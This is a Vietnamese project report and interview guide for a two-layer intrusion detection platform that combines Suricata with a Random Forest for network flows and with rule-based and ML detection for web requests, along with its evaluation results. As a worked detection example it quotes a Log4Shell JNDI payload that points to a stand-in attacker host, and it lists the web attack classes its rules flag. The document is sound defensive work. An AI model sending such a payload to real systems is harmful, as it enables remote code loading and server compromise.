# Báo cáo dự án: Nền tảng phát hiện mối đe doạ AI hai tầng

*Dual-Layer AI Threat Detection Platform — Network Flow + Web HTTP*

> Tài liệu này viết để **đọc hiểu từ đầu**, kể cả khi bạn chưa quen hết các khái niệm. Phần 1 giải thích kiến thức nền; phần 2–4 mô tả hệ thống hoạt động thế nào và vì sao thiết kế như vậy; phần 5–6 là kết quả và cách đọc kết quả cho đúng; phần 8 là các câu hỏi phỏng vấn hay gặp kèm cách trả lời.

---

## Mục lục
1. [Kiến thức nền cần nắm](#1-kiến-thức-nền-cần-nắm)
2. [Bài toán và mục tiêu](#2-bài-toán-và-mục-tiêu)
3. [Kiến trúc tổng thể](#3-kiến-trúc-tổng-thể)
4. [Chi tiết từng thành phần](#4-chi-tiết-từng-thành-phần)
5. [Phương pháp đánh giá (vì sao tin được con số)](#5-phương-pháp-đánh-giá)
6. [Kết quả và cách đọc](#6-kết-quả-và-cách-đọc)
7. [Các cải tiến so với phiên bản cũ](#7-các-cải-tiến-so-với-phiên-bản-cũ)
8. [Câu hỏi phỏng vấn thường gặp](#8-câu-hỏi-phỏng-vấn-thường-gặp)
9. [Hạn chế và hướng phát triển](#9-hạn-chế-và-hướng-phát-triển)

---

## 1. Kiến thức nền cần nắm

| Khái niệm | Giải thích ngắn | Trong dự án |
|---|---|---|
| **SOC** (Security Operations Center) | Đội giám sát an ninh 24/7: nhận cảnh báo, điều tra, phản ứng sự cố | Giao diện web chính là "bàn làm việc" của analyst SOC |
| **IDS / NIDS** | Hệ thống phát hiện xâm nhập; NIDS là IDS nhìn lưu lượng mạng | Engine A |
| **WAF** | Tường lửa ứng dụng web, chặn SQLi/XSS… dựa trên rule | Engine B mô phỏng phần phát hiện của WAF (ModSecurity CRS) |
| **Phát hiện bằng chữ ký** (signature) | So khớp mẫu đã biết (regex, luật Suricata). Chính xác, dễ giải thích, nhưng **mù với tấn công mới** | Suricata + 14 rule CRS |
| **Phát hiện bất thường** (anomaly / ML) | Học "bình thường trông thế nào" hoặc học từ dữ liệu có nhãn, rồi gắn cờ cái lệch. Bắt được cái mới nhưng **hay báo nhầm** | Random Forest, Autoencoder, Isolation Forest |
| **Triage** | Phân loại cảnh báo: *thật* (True Positive) hay *báo nhầm* (False Positive) | Nút TP/FP trên giao diện |
| **Alert fatigue** | Quá nhiều cảnh báo trùng lặp khiến analyst bỏ sót cái quan trọng | Cơ chế gộp sự cố ở cả 2 tầng |
| **MITRE ATT&CK** | Bộ từ điển chuẩn về chiến thuật/kỹ thuật tấn công (vd T1190 = khai thác ứng dụng public) | Mọi cảnh báo đều được ánh xạ |
| **Flow** | Một kết nối mạng (5-tuple: IP nguồn, cổng nguồn, IP đích, cổng đích, giao thức) cùng thống kê byte, gói, thời gian | Đơn vị phân tích của Engine A |
| **eve.json** | File log JSON của Suricata, mỗi dòng một sự kiện (`flow`, `alert`, `http`…) | Đầu vào của Engine A |
| **Precision / Recall / F1** | Precision: trong số cảnh báo, bao nhiêu % là thật. Recall: trong số tấn công, bắt được bao nhiêu %. F1: trung bình điều hoà của hai cái | Chỉ số chính |
| **FPR** (False Positive Rate) | % traffic bình thường bị báo nhầm. Với SOC, FPR 1% trên 1 triệu request = 10 000 cảnh báo rác | Ràng buộc FPR ≤ 1% khi chọn ngưỡng |
| **PR-AUC** | Diện tích dưới đường Precision-Recall: đo khả năng xếp hạng của mô hình mà không phụ thuộc ngưỡng | Cổng kiểm duyệt ≥ 0.85 |
| **Data leakage** (rò rỉ dữ liệu) | Thông tin của tập test "lọt" vào lúc huấn luyện làm điểm số đẹp giả tạo | Có 5 biện pháp chống, xem mục 5 |
| **Drift / PSI** | Dữ liệu thực tế "trôi" khác dữ liệu lúc huấn luyện. PSI (Population Stability Index) đo độ trôi mà không cần nhãn: < 0.1 ổn định, 0.1–0.25 vừa, > 0.25 lớn | Hiển thị cho mỗi lần phân tích mạng |
| **ONNX** | Định dạng mô hình chuẩn; huấn luyện bằng PyTorch/sklearn rồi chạy bằng `onnxruntime` nhẹ và nhanh | 3 mô hình web |

## 2. Bài toán và mục tiêu

**Vấn đề:** Dự án gốc (`ids_core/`) đã có một Hybrid NIDS tốt: Suricata + Random Forest, có pipeline đánh giá chống rò rỉ dữ liệu. Nhưng nó chỉ nhìn **tầng mạng**, giao diện là một web tĩnh viết bằng thư viện chuẩn, và không có quy trình làm việc của analyst. Trong khi đó, phần lớn tấn công thực tế nhắm vào **ứng dụng web** (SQLi, XSS, Log4Shell…), loại mà IDS mạng thường không đọc được payload.

**Mục tiêu:**
1. Giữ nguyên thế mạnh của Hybrid NIDS, đóng gói lại thành **Engine A**.
2. Xây mới **Engine B** cho tầng web: rule kiểu ModSecurity + ensemble 3 mô hình AI.
3. Hợp nhất cả hai vào **một nền tảng SOC**: cùng thang điểm, cùng MITRE, cùng cơ sở dữ liệu, cảnh báo thời gian thực, triage, báo cáo sự cố, học lại từ nhãn analyst.
4. Mọi con số đánh giá phải **trung thực và tái lập được**.

## 3. Kiến trúc tổng thể

```mermaid
flowchart TB
    subgraph Nguồn dữ liệu
        PCAP[".pcap / eve.json"]
        NGX["demo-nginx access.log"]
        API["API ingest"]
    end
    subgraph Backend FastAPI
        EA["Engine A<br/>Suricata + RF"]
        EB["Engine B<br/>CRS rules + ONNX AE/RF/IF"]
        NORM["Chuẩn hoá chung<br/>threat_score 0–1, severity, MITRE"]
        GRP["Gộp cảnh báo<br/>(chống alert fatigue)"]
    end
    PG[("PostgreSQL")]
    RD[("Redis<br/>Pub/Sub + cửa sổ 60s")]
    UI["React SOC Console"]
    PCAP --> EA
    NGX --> EB
    API --> EB
    EA --> NORM
    EB --> NORM
    NORM --> GRP --> PG
    EB <--> RD
    PG --> RD --> UI
    UI -- triage TP/FP --> PG
    PG -- nhãn --> RT["Huấn luyện lại + gate"] --> EB
```

**Luồng một cảnh báo web, ví dụ cụ thể:**
1. Kẻ tấn công gửi `GET /?x=${jndi:ldap://attacker.example/a}` vào website demo.
2. nginx ghi một dòng vào `access.log`. Tailer của backend đọc được trong vòng dưới 1 giây.
3. Parser tách IP, thời gian, method, path, query, status, User-Agent.
4. Redis cập nhật cửa sổ 60 giây của IP đó (số request, tỉ lệ lỗi 4xx/5xx, số đường dẫn khác nhau…).
5. Tạo vector 35 đặc trưng.
6. RuleEngine khớp rule `WEB-001 LOG4SHELL` (CRITICAL, MITRE T1190 + T1203).
7. Ensemble ONNX chấm điểm, ví dụ AE 0.98, RF 1.00, IF 0.71 → ML ≈ 0.99.
8. Cả rule lẫn ML cùng báo nên kiểu phát hiện là `CORROBORATED_ATTACK`, điểm 1.00, mức CRITICAL.
9. Nếu IP này đã có cảnh báo LOG4SHELL trong 5 phút gần nhất, hệ thống **cập nhật cảnh báo cũ** (×2, ×3…) thay vì tạo cảnh báo mới.
10. Lưu PostgreSQL, publish lên Redis, WebSocket đẩy lên giao diện. Analyst bấm vào, xem bằng chứng, đánh dấu TP, xuất báo cáo.

## 4. Chi tiết từng thành phần

### 4.1 Engine A — Tầng mạng (`backend/app/engines/network/`)

| Bước | Làm gì | File |
|---|---|---|
| 1. Chạy Suricata | `suricata -r file.pcap` sinh `eve.json`. Hỗ trợ 3 chế độ: native (trong Docker), WSL (Windows), off (chỉ nhận eve.json) | `suricata.py` |
| 2. Gom flow | Đọc từng dòng eve.json; sự kiện `alert` được gắn vào flow tương ứng (qua `flow_id` hoặc 5-tuple); tính 41 đặc trưng NSL-KDD bằng 2 cửa sổ trượt: **2 giây theo máy đích** (count, serror_rate…) và **100 kết nối gần nhất** (dst_host_*) | `core/suricata_parser.py` |
| 3. Chấm điểm | Bundle Random Forest (đã huấn luyện ở `1_training/`) trả về P(tấn công) và lớp: DoS / Probe / R2L / U2R / normal | `core/bundle.py` |
| 4. Giải thích | Với mỗi flow bị gắn cờ, liệt kê 3 đặc trưng lệch nhiều nhất so với traffic bình thường (z-score), vd `dst_host_srv_rerror_rate=0.92 (bình thường 0)` | `core/bundle.py` |
| 5. Kết hợp | Chữ ký + ML → `CORROBORATED_ATTACK` / `SIGNATURE_MATCH` / `ZERO_DAY_ANOMALY` / `BENIGN`, **lọc chữ ký nhiễu** của decoder | `mapping.py` |
| 6. Quy đổi điểm | Hiệu chỉnh sao cho ngưỡng của bundle ứng với 0.5. CORROBORATED ≥ 0.90 (CRITICAL); ZERO_DAY có mức sàn theo lớp (U2R ≥ 0.80…) | `mapping.py` |
| 7. MITRE | Probe → T1046, DoS → T1498, R2L → T1110, U2R → T1068, cộng từ khoá trong chữ ký (SCAN, exploit kit, C2…) | `mapping.py` |
| 8. Gộp sự cố | Theo (IP nguồn, cổng đích, giao thức, kết luận, loại), đếm số máy đích khác nhau | `analyzer.py` |
| 9. Drift | PSI của điểm số và của từng đặc trưng so với lúc huấn luyện | `core/drift.py` |

**Bundle `fpr02` nghĩa là gì?** Ngưỡng của Random Forest được chọn sao cho FPR trên tập validation ≤ 2% ("ngân sách FPR"). `fpr05` cho phép 5%, đổi lại bắt được nhiều hơn. Đây là quyết định vận hành mà một SOC thực sự phải cân nhắc.

### 4.2 Engine B — Tầng web (`backend/app/engines/web/` + `backend/app/ml/`)

**35 đặc trưng** chia 3 nhóm:

| Nhóm | Đặc trưng | Bắt được gì |
|---|---|---|
| 23 đặc trưng request | độ dài/độ sâu/entropy của path; độ dài/số tham số/entropy của query; tỉ lệ ký tự đặc biệt, chữ số, chữ hoa; có `%xx`; có mã hoá kép `%25xx`; phần mở rộng nhạy cảm (`.env`, `.git`, `.bak`…); số token tấn công; độ dài/entropy User-Agent; UA là scanner / bot; status, nhóm status; log kích thước response; giờ, thứ | Payload tấn công, công cụ quét |
| 7 đặc trưng cửa sổ 60 giây theo IP (Redis) | số request, tỉ lệ 4xx, tỉ lệ 5xx, số path khác nhau, tỉ lệ path khác nhau, khoảng cách trung bình giữa 2 request, tỉ lệ POST | Flood, brute-force, dò quét thư mục |
| 5 đặc trưng IP/GeoIP | IP nội bộ, IPv6, tra được địa lý, thuộc nhà cung cấp hosting, điểm rủi ro địa lý | Bối cảnh nguồn |

**RuleEngine** chuẩn hoá đầu vào như ModSecurity (giải mã URL 2 lần, bỏ byte NUL) rồi khớp 14 rule: `LOG4SHELL`, `COMMAND_INJECTION`, `SQL_INJECTION`, `XXE`, `XSS`, `LFI_RFI`, `PATH_TRAVERSAL`, `SSRF`, `CRLF_INJECTION`, `OPEN_REDIRECT`, `DOUBLE_ENCODING`, `SCANNER_UA`, `SENSITIVE_FILE_PROBE`, `NULL_BYTE`, cộng 2 rule ngưỡng `RATE_ANOMALY` và `HIGH_ERROR_RATE`. Có test riêng đảm bảo các mẫu "bẫy" như `q=select a size` hay `O'Reilly` **không** bị báo nhầm.

**Ensemble 3 mô hình**, mỗi mô hình bổ sung cho nhau:

| Mô hình | Cách học | Mạnh ở | Yếu ở |
|---|---|---|---|
| **Random Forest** | Có giám sát (học từ nhãn) | Chính xác nhất với tấn công đã biết | Có thể kém với dạng chưa từng thấy |
| **Autoencoder** (PyTorch) | Chỉ học traffic **bình thường**, rồi đo sai số tái tạo; request lạ thì tái tạo kém | Phát hiện cái "lạ" | Nhạy với traffic bình thường nhưng hiếm |
| **Isolation Forest** | Chỉ học traffic bình thường; điểm lạ bị "cô lập" sau ít lần chia | Nhẹ, không cần nhãn | Yếu nhất về độ chính xác |

**Trộn điểm:** `điểm = clip(max(ML, rule) + 0.15 × min(ML, rule))`. Rule cho một "mức sàn" dễ giải thích; ML nâng được những cái rule bỏ sót; khi cả hai đồng ý thì được cộng thêm. CRITICAL (≥ 0.90) chỉ dành cho trường hợp **rule và ML cùng đồng ý**.

**Trọng số ensemble:** mặc định *học từ dữ liệu*. Hệ thống tìm trên lưới (bước 0.05, mỗi mô hình ≥ 0.10) bộ trọng số tối đa hoá PR-AUC **trên tập calibration**. Trên CSIC, kết quả luôn hội tụ về AE 0.1 / RF 0.8 / IF 0.1. Trọng số cố định theo đề bài (0.4 / 0.4 / 0.2) vẫn dùng được qua `TDP_ENSEMBLE_WEIGHTS=fixed`.

### 4.3 Lớp hợp nhất (`backend/app/services/`, `backend/app/api/`)

- **Một bảng `threat_events`** cho cả hai tầng. Cột chung (điểm, mức độ, IP, MITRE, trạng thái triage) phục vụ lọc nhanh; cột `raw_details` (JSONB) lưu bằng chứng riêng của từng engine.
- **Thang mức độ thống nhất:** CRITICAL ≥ 0.90, HIGH ≥ 0.70, MEDIUM ≥ 0.50, LOW < 0.50.
- **Gộp cảnh báo web:** cùng (IP, loại, kiểu phát hiện) trong 5 phút thì gộp vào một sự cố, đếm số lần, giữ 10 URI mẫu. Một đợt flood 150 request chỉ còn 1 sự cố.
- **Đẩy thời gian thực:** cảnh báo từ MEDIUM trở lên → Redis Pub/Sub → WebSocket. Nhờ Redis, chạy nhiều backend cùng lúc vẫn thấy chung luồng cảnh báo.
- **Báo cáo sự cố** (Markdown/JSON): tóm tắt, MITRE có link, bằng chứng, các sự kiện khác của cùng IP trên **cả hai tầng**, ghi chú analyst, khuyến nghị xử lý theo loại tấn công.
- **Huấn luyện lại human-in-the-loop:** nhãn TP/FP của analyst trên cảnh báo web được thêm vào tập train với trọng số ×5. Mô hình mới chỉ được đưa vào dùng nếu qua **cổng kiểm duyệt**: F1 ≥ 0.80, PR-AUC ≥ 0.85, và F1 không giảm quá 0.02 so với mô hình đang chạy. Việc thay mô hình là atomic (đổi file `current.json`), nạp lại ngay mà không cần khởi động lại.

### 4.4 Hạ tầng

- `docker compose up` dựng 5 dịch vụ, có healthcheck và thứ tự khởi động.
- Schema PostgreSQL quản lý bằng **Alembic** (có chỉ mục GIN cho JSONB).
- Mọi xử lý nặng (Suricata, pandas, huấn luyện) chạy trong thread pool, nên event loop của FastAPI không bị chặn.
- Bảo mật cơ bản: API key tuỳ chọn cho endpoint ghi, giới hạn dung lượng upload, chống path traversal khi chọn mẫu, header bảo mật trên nginx frontend.

## 5. Phương pháp đánh giá

Điểm số cao rất dễ có nếu đánh giá sai. Dự án áp dụng **5 biện pháp chống rò rỉ dữ liệu**:

| # | Biện pháp | Vì sao cần |
|---|---|---|
| 1 | **Khử trùng lặp trước khi chia tập** | CSIC-2010 có 64% request trùng. Nếu không khử, cùng một request vừa ở train vừa ở test, mô hình chỉ cần "nhớ" là đạt điểm cao |
| 2 | **Chia tập theo IP nguồn** (GroupShuffleSplit) | Một phiên tấn công (cùng IP, cùng payload) không được nằm ở cả train và test. Có `assert` kiểm tra |
| 3 | **Chuẩn hoá (scaler) chỉ fit trên tập train** | Tránh để thống kê của tập test lọt vào |
| 4 | **Không gán status code giả theo nhãn** | CSIC không có response. Nếu cho request tấn công status 400/500 còn bình thường status 200, mô hình chỉ cần nhìn status là đoán đúng |
| 5 | **Ngưỡng và trọng số chọn trên tập calibration riêng** | Tập test chỉ dùng **một lần** để báo cáo, không dùng để tinh chỉnh |

Ngoài ra:
- **Đánh giá nhiều seed** (5 seed) và báo cáo trung vị kèm khoảng, thay vì chọn con số đẹp nhất.
- **Thử nghiệm LOFO** (leave-one-family-out): bỏ hẳn một họ tấn công khỏi train để đo khả năng bắt tấn công chưa từng thấy.
- **Kiểm tra ONNX khớp với sklearn** (sai lệch ≤ 1e-6), đảm bảo mô hình chạy thật giống mô hình đã đánh giá.
- **Không chỉnh phương pháp sau khi đã xem kết quả test.** Ví dụ: khi seed 5 trượt cổng kiểm duyệt, kết quả đó được ghi lại nguyên trạng.

## 6. Kết quả và cách đọc

### 6.1 CSIC-2010, chỉ dữ liệu thật, 5 seed

| | F1 | PR-AUC | Recall | FPR | Qua gate |
|---|---|---|---|---|---|
| Ensemble trọng số cố định | 0.906 [0.768–0.922] | 0.973 | 0.837 | 1.15% | 4/5 |
| **Ensemble trọng số học** | **0.949 [0.947–0.959]** | **0.987** | **0.915** | **0.90%** | **5/5** |
| Random Forest đơn lẻ | 0.950 | 0.991 | 0.921 | 1.3% | — |
| Autoencoder đơn lẻ | 0.621 | 0.877 | 0.457 | 1.2% | — |
| Isolation Forest đơn lẻ | 0.233 | 0.720 | 0.135 | 1.2% | — |

**Cách đọc:**
- Với trọng số cố định, seed 5 trượt cổng (F1 0.768): hai mô hình không giám sát yếu kéo điểm tấn công xuống, nên ngưỡng rơi vào vùng nhạy. **Cổng kiểm duyệt đã làm đúng việc**: mô hình đó không bao giờ được đưa vào dùng.
- Trọng số học giúp F1 ổn định hẳn (dao động giữa các seed giảm từ 0.155 xuống 0.012).
- Trên dữ liệu **có nhãn**, Random Forest gánh gần hết. AE/IF giữ vai trò dự phòng cho dạng tấn công không có nhãn (xem 6.2).

### 6.2 LOFO — tấn công chưa từng thấy (14 họ × 2 seed)

| Họ bị bỏ khỏi train | RF | AE | IF | Ensemble cố định | Ensemble học |
|---|---|---|---|---|---|
| sqli | 0.97 / 0.94 | 0.96 / 0.95 | 0.80 / 0.76 | 0.99 / 0.98 | 0.99 / 0.97 |
| xss | 0.97 / 0.98 | 0.96 / 0.93 | 0.28 / 0.43 | 0.98 / 0.99 | 0.98 / 0.98 |
| log4shell | 0.99 / 0.99 | 0.99 / 1.00 | 0.74 / 0.68 | 1.00 / 1.00 | 1.00 / 0.99 |
| redirect | 0.96 / 0.93 | 0.73 / 0.78 | 0.01 / 0.21 | 0.98 / 0.97 | 0.96 / 0.95 |
| scanner | 0.96 / 0.88 | 1.00 / 0.95 | 0.41 / 0.37 | 1.00 / 0.97 | 1.00 / 0.93 |
| bruteforce | 0.91 / 0.91 | 1.00 / 1.00 | 0.97 / 0.96 | 1.00 / 1.00 | 0.99 / 0.98 |
| **flood** | **0.05 / 0.27** | 0.13 / 0.44 | 0.23 / 0.26 | 0.11 / 0.43 | 0.06 / 0.39 |
| *(7 họ còn lại: traversal, lfi, cmdi, ssrf, crlf, double, xxe)* | ≥ 0.96 | ≥ 0.88 | 0.50–1.00 | ≥ 0.99 | ≥ 0.97 |

(Mỗi ô ghi `seed 42 / seed 7`, đều ở FPR ≈ 1%.)

**Cách đọc:**
- Với tấn công chưa thấy, **Autoencoder rất mạnh** (recall trung vị 0.99). Đó là lý do giữ trọng số tối thiểu 0.1 cho AE thay vì bỏ hẳn.
- Có một **đánh đổi thật**: trọng số cố định bắt tấn công chưa thấy tốt hơn khoảng 1 điểm; trọng số học tốt hơn khoảng 4 điểm F1 trên CSIC và ổn định hơn. Dự án chọn trọng số học làm mặc định và ghi rõ đánh đổi này.
- **Flood là điểm mù của AI**: một request flood riêng lẻ trông bình thường. Rule `RATE_ANOMALY` (đếm request/60 giây) bù vào. Đây là lập luận cụ thể cho thiết kế "rule + AI" thay vì "chỉ AI".
- **Lưu ý trung thực:** các họ trong dữ liệu tổng hợp có chung đặc trưng ở mức token (ký tự đặc biệt, từ khoá), nên con số "chưa từng thấy" ở đây lạc quan hơn tấn công zero-day ngoài đời.

### 6.3 Tầng mạng

| Mẫu | Flow | Kết luận | Ý nghĩa |
|---|---|---|---|
| SSH brute-force | 62 | 2 CORROBORATED + 52 ZERO_DAY | Chữ ký chỉ bắt 2 flow; RF bắt phần còn lại |
| Exploit kit Neutrino | 20 | 16 CORROBORATED | Chữ ký và ML đồng thuận cao |
| Botnet Donbot | 2 889 | 2 855 ZERO_DAY → **8 sự cố** | Gần như không có chữ ký; RF bắt được; gộp giúp giảm 360 lần số cảnh báo |
| CTU-13 bình thường | 1 026 | 1.3% gắn cờ | Tỉ lệ báo nhầm chấp nhận được |

## 7. Các cải tiến so với phiên bản cũ

| Vấn đề phát hiện | Cách xử lý | Tác động |
|---|---|---|
| Sự kiện decoder của Suricata (`TCPv4 invalid checksum`) bị coi là chữ ký tấn công nên traffic bình thường lên HIGH | Tách nhóm "chữ ký nhiễu": giữ làm bằng chứng nhưng không tính vào kết hợp | Lọc 78 chữ ký nhiễu trên mẫu CTU-13 bình thường |
| Mỗi flow là một cảnh báo, botnet sinh hàng nghìn cảnh báo | Gộp sự cố ở cả 2 tầng | Donbot: 2 889 → 8; flood: 150 → 1 |
| Giao diện cũ là web tĩnh, không triage | React SOC Console: thời gian thực, triage, báo cáo | Quy trình làm việc đầy đủ của analyst |
| Chỉ chạy được trên Windows có WSL | Suricata cài sẵn trong Docker, vẫn giữ chế độ WSL | Chạy được trên mọi nền tảng |
| Ngưỡng ensemble cố định 0.5 làm F1 trên CSIC tụt (0.79) | Chọn ngưỡng theo ngân sách FPR trên tập calibration | F1 0.79 → 0.89 (trọng số cố định) |
| Trọng số cố định kém ổn định | Học trọng số trên tập calibration | F1 0.906 → 0.949, 5/5 seed qua gate |
| Tailer chết âm thầm khi gọi `touch()` trên volume chỉ đọc | Chờ file xuất hiện, không ghi; log lỗi mọi task nền | Có test chặn tái diễn |
| Payload POST nằm trong body bị bỏ qua | Tính đặc trưng tham số trên cả query và body | Phân tích được nửa số request CSIC vốn là POST |

## 8. Câu hỏi phỏng vấn thường gặp

**Hỏi: Vì sao dùng cả rule lẫn AI? Chỉ AI không được sao?**
Đáp: Rule chính xác, dễ giải thích, analyst tin được, nhưng không bắt được cái mới. AI bắt được cái lạ nhưng có báo nhầm và khó giải thích. Thử nghiệm LOFO cho thấy AI bắt tốt các payload chưa từng thấy nhưng gần như mù với flood; rule ngưỡng tốc độ bù đúng chỗ đó. Khi cả hai cùng báo, tôi xếp CRITICAL; chỉ một bên thì thấp hơn.

**Hỏi: Làm sao bạn biết mô hình không "học vẹt"?**
Đáp: Năm biện pháp: khử trùng trước khi chia (CSIC có 64% trùng), chia theo IP nguồn, scaler chỉ fit trên train, không gán status code giả theo nhãn, chọn ngưỡng và trọng số trên tập calibration riêng. Thêm vào đó, tôi chạy 5 seed và báo cáo cả khoảng dao động, không chọn con số đẹp nhất.

**Hỏi: Bạn xử lý alert fatigue thế nào?**
Đáp: Gộp sự cố. Tầng mạng gộp theo IP nguồn, cổng đích, kết luận; tầng web gộp theo IP, loại tấn công, kiểu phát hiện trong 5 phút. Botnet Donbot từ 2 889 flow còn 8 sự cố. Ngoài ra chỉ đẩy realtime từ mức MEDIUM, và lọc các chữ ký nhiễu của Suricata.

**Hỏi: Nếu mô hình gặp traffic khác hẳn lúc huấn luyện thì sao?**
Đáp: Mỗi lần phân tích mạng đều tính PSI drift. Ví dụ mẫu quét cổng nhỏ bị RF coi là bình thường, nhưng PSI = 13.3 (mức "major") và giao diện tô đỏ, báo cho analyst rằng không nên tin vào kết luận "bình thường" đó.

**Hỏi: Analyst đánh dấu báo nhầm thì hệ thống học thế nào?**
Đáp: Nhãn TP/FP trên cảnh báo web được thêm vào tập train với trọng số ×5 khi huấn luyện lại. Mô hình mới phải qua cổng kiểm duyệt (F1 ≥ 0.80, PR-AUC ≥ 0.85, không giảm quá 0.02 F1) mới được thay. Thay mô hình là atomic, nên nếu trượt thì mô hình cũ vẫn chạy.

**Hỏi: Ánh xạ MITRE ATT&CK làm thế nào?**
Đáp: Tầng web: mỗi rule có sẵn kỹ thuật (SQLi → T1190, XSS → T1059.007, Log4Shell → T1190 + T1203, scanner → T1595.002…). Tầng mạng: theo lớp của RF (Probe → T1046, DoS → T1498, R2L → T1110, U2R → T1068) cộng từ khoá trong chữ ký Suricata.

**Hỏi: Precision và recall, cái nào quan trọng hơn với SOC?**
Đáp: Tuỳ tầng xử lý. Ở bước gửi cảnh báo cho analyst, FPR phải rất thấp vì 1% của hàng triệu request là hàng nghìn cảnh báo rác. Vì vậy tôi chọn ngưỡng theo "ngân sách FPR" (≤ 1% cho web, 2% hoặc 5% cho bundle mạng) rồi tối đa recall trong ràng buộc đó.

## 9. Hạn chế và hướng phát triển

**Hạn chế (đã đo và ghi nhận):**
- Dữ liệu tổng hợp dễ hơn thực tế; số đáng tin nhất là phần CSIC-2010.
- FPR trên traffic kiểu CSIC của mô hình trộn là 3.9%, do dùng một ngưỡng chung.
- AI không bắt được flood ở mức từng request.
- Log nginx không có body nên payload POST chỉ phân tích được qua API.
- Bộ dữ liệu mạng là các bộ học thuật (CIC-IDS2017, CTU-13), đã khá cũ.

**Hướng phát triển:**
- Hiệu chỉnh ngưỡng riêng cho từng website / từng nguồn dữ liệu.
- Tương quan chéo hai tầng: cùng IP vừa quét cổng (tầng mạng) vừa SQLi (tầng web) thì tự nâng mức độ.
- Tích hợp SIEM (xuất cảnh báo sang Elastic/Wazuh qua syslog hoặc webhook) và SOAR (tự chặn IP).
- Giải thích mô hình web bằng SHAP thay cho z-score.
- Đánh giá trên dữ liệu mới hơn (CIC-IDS2018, log web thật đã ẩn danh).
